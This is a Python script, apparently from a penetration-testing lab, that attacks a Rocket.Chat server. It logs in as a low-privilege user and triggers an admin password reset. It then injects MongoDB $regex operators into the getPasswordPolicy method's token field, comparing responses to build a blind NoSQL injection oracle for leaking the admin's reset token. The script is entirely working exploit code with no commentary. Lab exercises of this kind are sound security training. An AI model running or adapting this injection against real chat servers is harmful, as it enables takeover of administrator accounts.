import requests

url = "http://192.168.58.164:3000"

# Login
r = requests.post(url + "/api/v1/login",
    json={"user": "test", "password": "!QAZ2wsx"})
data = r.json()["data"]
headers = {
    "Content-Type": "application/json",
    "X-Auth-Token": data["authToken"],
    "X-User-Id": data["userId"]
}

# Trigger reset
requests.post(url + "/api/v1/users.forgotPassword",
    json={"email": "admin@chatty.offsec"})

path = "/api/v1/method.call/getPasswordPolicy"

# Test 1: definitely wrong token
p1 = (
    '{"message":"{\\"msg\\":\\"method\\",'
    '\\"method\\":\\"getPasswordPolicy\\",'
    '\\"params\\":[{\\"token\\":{\\"$regex\\":'
    '\\"^ZZZZZ\\"}}]}"}'
)
r1 = requests.post(url + path, headers=headers, data=p1)
print("=== WRONG TOKEN ===")
print(f"Status: {r1.status_code}")
print(f"Length: {len(r1.text)}")
print(f"Body: {r1.text}")

# Test 2: match all
p2 = (
    '{"message":"{\\"msg\\":\\"method\\",'
    '\\"method\\":\\"getPasswordPolicy\\",'
    '\\"params\\":[{\\"token\\":{\\"$regex\\":'
    '\\"^.+\\"}}]}"}'
)
r2 = requests.post(url + path, headers=headers, data=p2)
print("\n=== MATCH ALL ===")
print(f"Status: {r2.status_code}")
print(f"Length: {len(r2.text)}")
print(f"Body: {r2.text}")

# Test 3: empty string token
p3 = (
    '{"message":"{\\"msg\\":\\"method\\",'
    '\\"method\\":\\"getPasswordPolicy\\",'
    '\\"params\\":[{\\"token\\":\\"test\\"}]}"}'
)
r3 = requests.post(url + path, headers=headers, data=p3)
print("\n=== STRING TOKEN ===")
print(f"Status: {r3.status_code}")
print(f"Length: {len(r3.text)}")
print(f"Body: {r3.text}")
